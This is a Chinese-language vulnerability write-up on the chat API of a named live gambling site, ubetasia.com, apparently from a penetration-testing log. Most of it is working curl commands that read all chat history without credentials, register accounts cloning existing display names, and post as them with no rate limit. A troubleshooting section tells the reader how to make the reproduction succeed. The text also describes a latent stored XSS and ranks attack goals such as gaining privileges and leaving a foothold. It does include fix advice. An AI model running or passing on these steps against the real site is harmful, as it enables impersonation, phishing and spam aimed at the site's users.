# ubetasia.com /backend/chat/messages — 匿名读取全部大厅消息 + 登录态写入零限速（隐藏聊天室残留接口）

## 前置条件
- 读取：无任何凭据（连 X-LuckOne-Audience 头都不需要）。
- 写入：任意 PLAYER 账号 token（POST /backend/auth/register 零验证注册即可取得；displayName 无唯一性校验）。

## 复现

```bash
# ① 匿名全量读（无任何头）→ 判据：HTTP 200 {"room":"global","items":[...全部历史]}，单次返回全量、无分页墙
curl -s https://ubetasia.com/backend/chat/messages
# 消息对象含作者 displayName 与头像路径：{"id":1,"room":"global","author":{"name":"ChatProbe","avatarUrl":null},"text":"probe1","imageUrl":null,"createdAt":"..."}

# ② 匿名读房间注册表 → 200 [{"id":"global","zh":"全球","en":"Global"}]
curl -s https://ubetasia.com/backend/chat/rooms

# ③ 注册重名伪装账号（displayName 与既有作者相同，两次注册同名均 201 → displayName 不做唯一性校验）
curl -s -X POST https://ubetasia.com/backend/auth/register -H 'Content-Type: application/json' \
  -H 'X-LuckOne-Audience: player' \
  -d '{"email":"<随机>@example.com","password":"Exp01oit!Pass_x","displayName":"ChatProbe","acceptedTerms":true}'

# ④ 用返回 accessToken 发帖 → 201；匿名读回 author.name 与原账号消息不可区分
curl -s -X POST https://ubetasia.com/backend/chat/messages -H "Authorization: Bearer <TOKEN>" \
  -H 'Content-Type: application/json' -d '{"text":"probe1"}'

# ⑤ 写入零限速判据：同 token 连续 POST ≥12 次，间隔无延迟 → 全部 201，无 429 / Retry-After / 验证码（单条 text 上限 2000 字符）
```

## 写面边界复核（全部阴性，利用上限封死）
- 无 token POST → 401 {"message":"missing_token"}（写面有门禁，读面无）
- room 白名单仅 global：GET ?room=support → 404 chat_room_not_found；POST /backend/chat/rooms → 404 Cannot POST（无法建房）
- DTO 白名单拒绝 imageUrl/attachment/userId 等字段（400 property should not exist）
- PUT /backend/chat/messages/{id} → 404 Cannot PUT；DELETE → 404 Cannot DELETE；GET 单条 → 404 Cannot GET（无删改/单条路由，无法删除或篡改他人消息）
- 作者身份严格取自 JWT，role 恒 PLAYER，不可伪造

## XSS 定性（潜伏态，当前不可利用）
text 与 displayName 服务端零转义原样存 HTML，但响应为 application/json + nosniff，且全站无渲染消费端：GET /chat → 308 location:/，首页/home/user/host/help/support 共 22-24 个 chunk 中 grep "chat/messages" 零命中。存储型 XSS 属潜伏态。

## 利用结论（判据：拿权限 / 拿数据 / 留入口）
| 方向 | 判定 | 依据 |
|---|---|---|
| 拿权限 | 不可行 | 作者身份取自 JWT、无提权字段、无删改/管理路由、无私房 |
| 拿数据 | 无价值 | 匿名可读范围仅 global 单房全量历史 |
| 留入口 | 不可行 | 无上传/附件通道（DTO 白名单）、无渲染消费端（存储型 XSS 潜伏）、无管理面 |

唯一实质利用产出：**displayName 重名伪装写入原语**——任何攻击者可注册与站点官方/任意玩家同名的账号发帖；当前因无消费端无人可见，一旦前端出现聊天渲染，本面立即升级为"官方身份社工钓鱼 + 存储型 XSS"组合（潜伏资产）。

## 修复建议
① 全局匿名关闭 chat 读接口；② displayName 加唯一性/敏感名（官方、admin、客服等）保留字校验；③ 写入加限速；④ 上线消费端前对 text/displayName 做输出转义。

## 失败时常见原因
- 读接口 401/404：检查是否带了多余鉴权头——该接口设计上完全匿名，任何头都不需要；404 多为路径笔误（/backend/chat/messages，注意前缀是 /backend 不是 /api）；
- 写入 401 missing_token：token 缺失或过期（PLAYER JWT 12h HS256, aud=player），重新 POST /backend/auth/register 取 accessToken；
- 写入 400 property should not exist：body 含 DTO 白名单外字段，只传 text；
- ?room= 非 global → 404 chat_room_not_found（房间白名单）。

## Provenance（原记录）
本机 curl 直连 2026-11-04；深度实测过程见 fact#3788/#3790（意图 #3727），入口首次发现见 fact#3720（意图 #3655），finding 于意图 #3987 重新复现匿名读与 item 结构。